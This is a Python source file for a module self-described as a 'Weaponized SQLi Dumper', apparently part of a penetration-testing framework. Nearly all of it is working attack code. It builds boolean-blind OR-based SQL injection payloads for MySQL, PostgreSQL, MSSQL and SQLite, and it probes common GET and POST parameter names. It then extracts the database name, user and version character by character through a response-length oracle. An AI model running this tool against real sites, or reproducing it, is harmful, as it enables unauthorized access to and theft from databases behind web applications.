#!/usr/bin/env python3
"""TànPhá V6.3 — Weaponized SQLi Dumper (Boolean-Blind OR-based)."""

import html
import random
import string
import time
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

from modules.base import BaseModule
from core.context import TargetContext, Evidence, Finding
from core.verification import VerificationResult, VerificationStatus

class MarkerGen:
    def __init__(self):
        self.prefix = "".join(random.choices(string.ascii_uppercase, k=6))
        self.n = 0
    def next(self):
        self.n += 1
        return f"Q{self.prefix}{self.n}Z"

# ============================================================
# Payload Builders
# ============================================================
class PayloadBuilder:
    name = "base"
    def set_mode(self, use_quotes: bool): pass
    def length_sql(self, sub): raise NotImplementedError
    def char_sql(self, sub, pos): raise NotImplementedError
    def version_sql(self): raise NotImplementedError
    def user_sql(self): raise NotImplementedError
    def db_sql(self): raise NotImplementedError
    def comment(self): return "-- -"

class MySQLBuilder(PayloadBuilder):
    name = "mysql"
    def length_sql(self, sub): return f"LENGTH(({sub}))"
    def char_sql(self, sub, pos): return f"ASCII(SUBSTRING(({sub}),{pos},1))"
    def version_sql(self): return "version()"
    def user_sql(self): return "user()"
    def db_sql(self): return "database()"

class PostgreSQLBuilder(PayloadBuilder):
    name = "postgresql"
    def length_sql(self, sub): return f"LENGTH(CAST(({sub}) AS TEXT))"
    def char_sql(self, sub, pos): return f"ASCII(SUBSTRING(CAST(({sub}) AS TEXT),{pos},1))"
    def version_sql(self): return "version()"
    def user_sql(self): return "current_user"
    def db_sql(self): return "current_database()"

class MSSQLBuilder(PayloadBuilder):
    name = "mssql"
    def length_sql(self, sub): return f"LEN(CAST(({sub}) AS NVARCHAR(MAX)))"
    def char_sql(self, sub, pos): return f"ASCII(SUBSTRING(CAST(({sub}) AS NVARCHAR(MAX)),{pos},1))"
    def version_sql(self): return "@@version"
    def user_sql(self): return "SYSTEM_USER"
    def db_sql(self): return "DB_NAME()"

class SQLiteBuilder(PayloadBuilder):
    name = "sqlite"
    def length_sql(self, sub): return f"LENGTH(({sub}))"
    def char_sql(self, sub, pos): return f"UNICODE(SUBSTR(({sub}),{pos},1))"
    def version_sql(self): return "sqlite_version()"
    def user_sql(self): return "'sqlite'"
    def db_sql(self): return "'main'"

BUILDERS = {"mysql": MySQLBuilder(), "postgresql": PostgreSQLBuilder(),
            "mssql": MSSQLBuilder(), "sqlite": SQLiteBuilder()}
FALLBACK_ORDER = ["postgresql", "mysql", "mssql", "sqlite"]

# ============================================================
# Core Dumper — Boolean-Based Blind
# ============================================================
class SQLiDumper:
    PREFIXES = ["'", "')", "-1"]

    def __init__(self, http_client, auth_checker, base_url, param, method="GET", timeout=15, dbms_hint=None):
        self.http = http_client
        self.auth = auth_checker
        self.base_url = base_url
        self.param = param
        self.method = method.upper()
        self.timeout = timeout
        self.dbms = dbms_hint
        self.builder = None
        self.prefix = "'"
        self.true_len = 0
        self.false_len = 0
        self.request_count = 0

    def _post_url(self):
        p = urlparse(self.base_url)
        return urlunparse((p.scheme, p.netloc, p.path, "", "", ""))

    def _get_url(self, payload):
        p = urlparse(self.base_url)
        q = dict(parse_qsl(p.query, keep_blank_values=True))
        q[self.param] = payload
        return urlunparse((p.scheme, p.netloc, p.path, p.params, urlencode(q, safe=""), p.fragment))

    def _send(self, payload):
        if self.http is None: return None
        self.request_count += 1
        try:
            if self.method == "POST":
                res = self.http.request("POST", self._post_url(), data={self.param: payload, "Submit": "Submit"}, headers={"Referer": self.base_url}, auth_checker=self.auth, bypass_mutation=True, timeout=self.timeout)
            else:
                res = self.http.request("GET", self._get_url(payload), target_param=self.param, auth_checker=self.auth, bypass_mutation=True, timeout=self.timeout)
            return res.response if res and res.response is not None else None
        except Exception as e:
            print(f"  [!] send error: {e.__class__.__name__}")
            return None

    # ---------- Boolean oracle (OR-based) ----------
    def _confirm_boolean(self, builder):
        """Test OR 1=1 vs OR 1=2. Return True if lengths differentiate."""
        true_r = self._send(f"{self.prefix} OR 1=1 {builder.comment()}")
        false_r = self._send(f"{self.prefix} OR 1=2 {builder.comment()}")
        if true_r is None or false_r is None: return False
        if true_r.status_code >= 400 or false_r.status_code >= 400: return False
        tl, fl = len(true_r.text), len(false_r.text)
        if abs(tl - fl) < 500:
            print(f"    [*] oracle too similar (T={tl}, F={fl})")
            return False
        self.true_len, self.false_len = tl, fl
        return True

    def _is_true(self, r):
        if r is None: return None
        if r.status_code >= 400: return None
        actual = len(r.text)
        return abs(actual - self.true_len) < abs(actual - self.false_len)

    def _bool_test_safe(self, expr, builder):
        """Returns True/False/None (None=error)."""
        payload = f"{self.prefix} OR ({expr}) {builder.comment()}"
        for attempt in range(2):
            r = self._send(payload)
            if r is None:
                if attempt == 0: time.sleep(0.5); continue
                return None
            if r.status_code >= 400:
                if attempt == 0: time.sleep(0.5); continue
                print(f"    [!] HTTP {r.status_code} on: {expr[:60]}")
                return None
            return self._is_true(r)
        return None

    # ---------- Binary search ----------
    def _extract_length(self, subquery, builder, max_len=100):
        low, high = 0, max_len
        while low < high:
            mid = (low + high + 1) // 2
            expr = f"{builder.length_sql(subquery)}>={mid}"
            result = self._bool_test_safe(expr, builder)
            if result is True:
                low = mid
            elif result is False:
                high = mid - 1
            else:
                print(f"    [!] length search aborted at mid={mid}")
                return -1
        return low

    def _extract_char(self, subquery, pos, builder):
        low, high = 32, 126
        while low < high:
            mid = (low + high) // 2
            expr = f"{builder.char_sql(subquery, pos)}>{mid}"
            result = self._bool_test_safe(expr, builder)
            if result is True:
                low = mid + 1
            elif result is False:
                high = mid
            else:
                print(f"    [!] char search aborted at pos={pos}")
                return None
        return chr(low) if 32 <= low <= 126 else ""

    def _extract_string(self, subquery, builder, max_len=80, label=""):
        length = self._extract_length(subquery, builder, max_len)
        if length <= 0 or length > max_len:
            print(f"    [-] {label}: length={length} (skip)")
            return ""
        print(f"    [*] {label}: length={length}, extracting...")
        result = ""
        for pos in range(1, length + 1):
            c = self._extract_char(subquery, pos, builder)
            if c is None:
                print(f"    [!] {label}: aborted at pos={pos}, partial='{result}'")
                return result
            if not c:
                break
            result += c
            if pos % 10 == 0 or pos == length:
                print(f"        [{pos}/{length}] {result!r}")
        return result

    # ---------- Dialect attack ----------
    def try_dialect(self, builder_name, prefix):
        builder = BUILDERS[builder_name]
        self.prefix = prefix

        print(f"[*] Try {builder_name} (prefix={prefix!r})")

        if not self._confirm_boolean(builder):
            print(f"[-] {builder_name}: boolean oracle failed")
            return None

        print(f"[+] {builder_name}: CONFIRMED INJECTABLE (T={self.true_len}, F={self.false_len})")
        self.builder = builder
        self.dbms = builder_name

        info = {}
        for key, expr, max_len in (
            ("db", builder.db_sql(), 40),
            ("user", builder.user_sql(), 40),
            ("version", builder.version_sql(), 80),
        ):
            try:
                print(f"    [*] extracting {key}...")
                val = self._extract_string(expr, builder, max_len=max_len, label=key)
                if val:
                    info[key] = val
                    print(f"    [+] {key}: {val!r}")
                else:
                    print(f"    [-] {key}: empty")
            except Exception as e:
                print(f"    [!] {key} failed: {e}")

        if not info:
            print(f"[-] {builder_name}: no data extracted")
            return None

        text = f"Boolean-blind SQLi confirmed via {self.method} param={self.param}. "
        text += "Extracted: " + ", ".join(f"{k}={v}" for k, v in info.items())
        return {"dbms": builder_name, "method": self.method, "param": self.param,
                "info": info, "tables": [], "target": None,
                "columns": [], "data": [], "evidence_text": text}

    def run(self):
        print("[*] Starting boolean-blind detection...")
        for prefix in self.PREFIXES:
            for name in FALLBACK_ORDER:
                result = self.try_dialect(name, prefix)
                if result: return result
        return None

# ============================================================
# Framework Adapter
# ============================================================
class SQLiDumperModule(BaseModule):
    name = "SQLiDumper"
    module_id = "sqli_dump"
    version = "6.3 (boolean-blind OR)"
    vulnerability_class = "SQL_INJECTION"
    default_impact = "DATABASE_ACCESS"
    default_privilege = "LIMITED"

    COMMON_PARAMS = ["id", "user_id", "uid", "user", "cat", "category", "article", "post", "page", "q"]
    NON_INJECTABLE = ("csrf", "token", "submit", "answer", "button", "s")
    MAX_TRIES = 3

    def _param_candidates(self, context):
        discovered = [p for p in (context.discovery.parameters or []) if p and p.lower() not in self.NON_INJECTABLE]
        ordered = discovered[:]
        for p in self.COMMON_PARAMS:
            if p not in ordered: ordered.append(p)
        return ordered

    def _methods(self, context):
        first = (getattr(context.discovery, "form_method", "") or "GET").upper()
        if first not in ("GET", "POST"): first = "GET"
        return [first, "POST" if first == "GET" else "GET"]

    def _dumper(self, context, method, param, checker, dbms_hint=None):
        return SQLiDumper(http_client=context.http_client, auth_checker=checker,
                          base_url=context.target.base_url, param=param,
                          method=method, dbms_hint=dbms_hint)

    def can_run(self, context: TargetContext) -> bool:
        return bool(context.target.base_url)

    def assess(self, context: TargetContext, scope_checker=None):
        print("=== TànPhá SQLi Dumper v6.3 (boolean-blind OR) ===")
        params = self._param_candidates(context)
        methods = self._methods(context)
        tries = 0
        for method in methods:
            for param in params:
                if tries >= self.MAX_TRIES: break
                tries += 1
                d = self._dumper(context, method, param, scope_checker)
                print(f"  --> try {method} param={param!r}")
                result = d.run()
                if not result: continue

                text = result["evidence_text"]
                print(f"[*] Total requests: {d.request_count}")

                return [Evidence(
                    attempt_id="sqli_dump_blind",
                    module_id=self.module_id, module_version=self.version,
                    location=context.target.base_url, parameter=param,
                    outcome="DUMP_SUCCESS", reason_code="BLIND_SQLI",
                    reason_detail=text, confidence=0.90, evidence_text=text,
                    assess_payload=f"method={method};param={param};dbms={result['dbms']};prefix={d.prefix!r}",
                    baseline_reference=f"{method}:{param}:{result['dbms']}:{d.prefix}",
                )]
        print("[-] sqli_dump: all combinations failed.")
        return []

    def verify(self, context: TargetContext, evidence: Evidence, scope_checker=None) -> VerificationResult:
        ref = evidence.baseline_reference or "GET:id:postgresql:'"
        parts = ref.split(":")
        method, param = parts[0], parts[1]
        dbms, prefix = parts[2], parts[3]
        d = self._dumper(context, method, param, scope_checker, dbms_hint=dbms)
        d.prefix = prefix
        result = d.run()
        if result:
            return VerificationResult(
                status=VerificationStatus.VALIDATED, confidence=0.90,
                reason_code="BLIND_SQLI_CONFIRMED",
                reason_detail=f"Boolean oracle re-confirmed via {method} param={param} dbms={dbms}",
                verify_payload=f"method={method};param={param};dbms={dbms}"
            )
        return VerificationResult(
            status=VerificationStatus.REJECTED, confidence=0.0,
            reason_code="BOOLEAN_FAIL",
            reason_detail=f"Re-test failed via {method} param={param}.",
            verify_payload=""
        )

    def exploit(self, context: TargetContext, finding: Finding):
        return []
